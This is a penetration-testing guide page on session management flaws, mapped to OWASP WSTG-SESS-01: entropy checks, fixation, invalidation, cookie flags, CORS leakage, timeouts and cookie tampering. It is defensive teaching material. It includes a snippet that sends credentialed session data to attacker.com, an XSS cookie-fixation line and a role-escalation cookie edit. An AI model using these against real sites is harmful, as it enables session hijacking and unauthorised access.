# Session Management

> **OWASP Mapping:** WSTG-SESS-01 — Testing for Session Management Schema
> **OWASP Top 10:** A07:2021 — Identification and Authentication Failures
> **CWE:** CWE-384
> **Detection Risk:** Low
> **Impact Risk:** High

---

## Strategic Overview

Session management is the mechanism that binds a user's authenticated state to subsequent HTTP requests. Since HTTP is stateless, the session token becomes the de facto credential after initial authentication -- whoever possesses a valid session token owns the session. Weaknesses in session management are therefore functionally equivalent to authentication bypasses.

The attack surface spans token generation (predictability, entropy), token handling (transport, storage, exposure), and session lifecycle (fixation, invalidation, timeout). Detection risk is low because session-related attacks often involve legitimate-looking requests with valid tokens, producing minimal anomalous signal in standard monitoring.

---

## Technical Deep-Dive

### Session ID Analysis

**Length and Entropy Assessment**

Effective session IDs require sufficient length and randomness to resist brute force prediction. Minimum recommended entropy is 128 bits.

```
Weak session ID patterns:
- Sequential: session=1001, session=1002
- Timestamp-based: session=1709000000
- User-derived: session=base64(username:timestamp)
- Short numeric: session=83721

Strong session ID:
- session=a3f8b7c2d1e9f0a4b5c6d7e8f9012345abcdef01234567890abcdef12345678
```

**Burp Sequencer Analysis:**

1. Identify the session token (cookie, header, or body parameter)
2. Capture the login response and send to Sequencer
3. Define the token location in the response
4. Configure live capture: minimum 10,000 samples for reliable analysis
5. Start live capture -- Sequencer automatically requests new tokens
6. Review results:
   - Overall quality: effective entropy in bits
   - Character-level analysis: distribution uniformity
   - Bit-level analysis: bias detection across bit positions
7. Effective entropy below 64 bits is weak; below 48 bits is critical

**Character Set Assessment:**

```
Hexadecimal (0-9, a-f): 4 bits per character
Alphanumeric (0-9, a-z, A-Z): ~5.95 bits per character
Base64 (A-Z, a-z, 0-9, +, /): 6 bits per character

For 128-bit effective entropy:
- Hex: minimum 32 characters
- Alphanumeric: minimum 22 characters
- Base64: minimum 22 characters
```

### Session Fixation Testing

Session fixation forces a known session ID onto a victim. If the application does not regenerate the session ID after authentication, the attacker controls the victim's post-login session.

**Attack Flow:**

```
1. Attacker obtains a valid unauthenticated session ID:
   GET /login HTTP/1.1
   Response: Set-Cookie: session=ATTACKER_KNOWN_SID

2. Attacker delivers this session ID to victim:
   - URL parameter: https://target.com/login?session=ATTACKER_KNOWN_SID
   - Via XSS: document.cookie="session=ATTACKER_KNOWN_SID"
   - Via meta tag injection in HTML email

3. Victim authenticates using the fixed session ID
4. Attacker uses the same session ID to access the authenticated session
```

**Testing Steps:**

```
1. Visit the application and note the session ID (pre-authentication)
2. Authenticate with valid credentials
3. Compare the session ID after authentication with the pre-authentication value
4. If SAME: session fixation vulnerability confirmed
5. If DIFFERENT: application regenerates session ID (secure)
```

**Additional fixation vectors:**
- Test if the application accepts session IDs from URL parameters
- Test if session IDs can be set via subdomain cookies
- Check if the application accepts client-supplied session IDs that it did not generate

### Session Invalidation Testing

**After Logout:**

```
1. Authenticate and capture the session cookie
2. Perform normal application operations to verify the session works
3. Click logout
4. Replay a request using the old session cookie in Burp Repeater
5. If the application returns authenticated content, the session was not invalidated
```

**After Password Change:**

```
1. Open two browser sessions with the same account
2. In Session A: change the account password
3. In Session B: attempt to access protected resources
4. If Session B remains valid, password change does not invalidate other sessions
```

**After Administrative Account Disable:**

```
1. Authenticate with a test account
2. Have an admin disable the account (or change role/permissions)
3. Continue using the existing session
4. If access continues, account state changes are not reflected in active sessions
```

### Concurrent Session Handling

Test whether the application limits the number of simultaneous sessions:

```
1. Authenticate from Browser A -> Session A active
2. Authenticate from Browser B -> Session B active
3. Check if Session A is still valid
4. Authenticate from Browser C -> Session C active
5. Check if Sessions A and B are still valid
```

Possible behaviors:
- Unlimited concurrent sessions (common, less secure)
- New session invalidates previous session (most restrictive)
- Maximum N concurrent sessions, oldest terminated
- User receives notification of concurrent login

### Cookie Attribute Testing

Examine each session-related cookie for security attributes:

**Secure Flag:**
```
Set-Cookie: session=abc123; Secure
```
Without `Secure`, the cookie is sent over unencrypted HTTP connections, exposing it to network interception. Test by accessing the HTTP version of the application.

**HttpOnly Flag:**
```
Set-Cookie: session=abc123; HttpOnly
```
Without `HttpOnly`, JavaScript can access the cookie via `document.cookie`, enabling theft via XSS. Test by executing `document.cookie` in browser console.

**SameSite Attribute:**
```
Set-Cookie: session=abc123; SameSite=Strict  (no cross-origin sending)
Set-Cookie: session=abc123; SameSite=Lax     (sent on top-level GET navigations)
Set-Cookie: session=abc123; SameSite=None    (always sent, requires Secure)
```
`SameSite=None` or missing SameSite enables cross-site request forgery. Test with a CSRF page on a different origin.

**Domain Attribute:**
```
Set-Cookie: session=abc123; Domain=.target.com
```
Overly broad domain scope (e.g., `.target.com` instead of `app.target.com`) allows any subdomain to access the cookie. If an attacker controls any subdomain, session theft is possible.

**Path Attribute:**
```
Set-Cookie: session=abc123; Path=/app
```
Verify the path is appropriately scoped. `Path=/` makes the cookie available to every path on the domain.

**Expires/Max-Age:**
```
Set-Cookie: session=abc123; Expires=Thu, 01 Jan 2099 00:00:00 GMT
```
Excessive expiration creates a wide window for session hijacking. Persistent cookies survive browser restarts.

**Burp HTTP History Inspection:**

1. In Proxy > HTTP History, filter for `Set-Cookie` responses
2. Examine each cookie for the attributes above
3. Use Burp's response analysis to flag missing security attributes
4. Check all cookie-setting responses, not just the login response

### Session Binding

Some applications bind sessions to additional client properties:

**IP Address Binding:**
```
1. Authenticate and establish a session
2. Replay the session cookie from a different IP (e.g., via VPN or proxy)
3. If access continues, the session is not IP-bound
```

**User-Agent Binding:**
```
1. Authenticate with a specific User-Agent
2. Replay the session cookie with a different User-Agent
3. If access continues, the session is not UA-bound
```

**Note:** Session binding to IP or UA improves security but causes usability issues (mobile users, proxied connections). Most modern applications opt for other controls.

### Cross-Site Session Leakage

Sessions can leak through various cross-site channels:

**Referer Header Leakage:**
If the session ID appears in the URL (query parameter or path), it leaks via Referer headers to any external resources loaded on the page.

**Cross-Origin Resource Sharing (CORS) Misconfiguration:**
```http
# Dangerous CORS configuration
Access-Control-Allow-Origin: *
Access-Control-Allow-Credentials: true
```
This allows any origin to make credentialed requests, potentially stealing session data.

**Testing:**
```html
<!-- Host on attacker domain -->
<script>
fetch('https://target.com/api/session', {credentials: 'include'})
  .then(r => r.json())
  .then(d => fetch('https://attacker.com/log?data=' + JSON.stringify(d)));
</script>
```

### Absolute vs Idle Timeout Testing

**Absolute Timeout (Maximum Session Duration):**

```
1. Authenticate at time T
2. Continuously use the application (prevent idle timeout)
3. Note when the session is forcibly terminated
4. Recommended: 8-24 hours for standard applications, 15-30 minutes for sensitive
```

**Idle Timeout (Inactivity Timeout):**

```
1. Authenticate and note the session token
2. Wait without making any requests (5 min, 10 min, 15 min, 30 min, 1 hour)
3. At each interval, send a request with the session token
4. Note when the session becomes invalid
5. Recommended: 5-15 minutes for sensitive applications, 30-60 minutes for standard
```

**Testing for Timeout Extension:**
- Check if any background requests (heartbeat, keepalive) extend the idle timeout
- Test if the idle timer resets on any request or only specific requests
- Verify that timeout applies consistently across all endpoints (web and API)

### Privilege Escalation via Session Manipulation

**Session Parameter Tampering:**

If session data is stored client-side (in cookies or tokens):

```
# Decode and inspect the session cookie
# Base64-encoded session:
Cookie: session=eyJ1c2VyIjoiam9obiIsInJvbGUiOiJ1c2VyIn0=
Decoded: {"user":"john","role":"user"}

# Tamper:
Modified: {"user":"john","role":"admin"}
Re-encoded: eyJ1c2VyIjoiam9obiIsInJvbGUiOiJhZG1pbiJ9
```

**Session ID Prediction:**
If session IDs follow a predictable pattern, generate tokens for other users:

```
Current session:  user_1001_sess_a8f3
Predicted target: user_1002_sess_a8f4
```

**Horizontal Session Manipulation:**
Test if modifying user-identifying portions of the session grants access to other users' data within the same privilege level.

---

## Detection & Mitigation Awareness

Defenders monitor for:
- Session token usage from multiple IPs simultaneously
- Session usage after logout events in authentication logs
- Session tokens with unexpected format or length
- Rapid session creation (fixation attack preparation)
- Session reuse after password change events

**Well-implemented session management includes:**
- Cryptographically random session ID generation (minimum 128-bit entropy)
- Session regeneration after authentication state changes
- Server-side session storage with signed session identifiers
- All security attributes on cookies (Secure, HttpOnly, SameSite=Strict)
- Both absolute and idle timeouts enforced server-side
- Session invalidation on logout, password change, and privilege change

---

## Cross-References

- [Cookie Security](../11-cryptography-and-tokens/cookie-security.md) -- Detailed cookie attribute analysis
- [Token Predictability](../11-cryptography-and-tokens/token-predictability.md) -- Sequencer-based entropy analysis
- [Brute Force and Credential Stuffing](brute-force-and-credential-stuffing.md) -- Session behavior post-authentication
- [JWT Attacks](jwt-attacks.md) -- JWT-based session tokens
- [OAuth/OIDC Attacks](oauth-oidc-attacks.md) -- OAuth token session management

---

## References

- OWASP Testing Guide: WSTG-SESS-01 through WSTG-SESS-09
- OWASP Session Management Cheat Sheet
- RFC 6265: HTTP State Management Mechanism (Cookies)
- CWE-384: Session Fixation
- CWE-613: Insufficient Session Expiration
- CWE-614: Sensitive Cookie in HTTPS Session Without 'Secure' Attribute
- PortSwigger Web Security Academy: Session Management Vulnerabilities
- Burp Suite Documentation: Sequencer
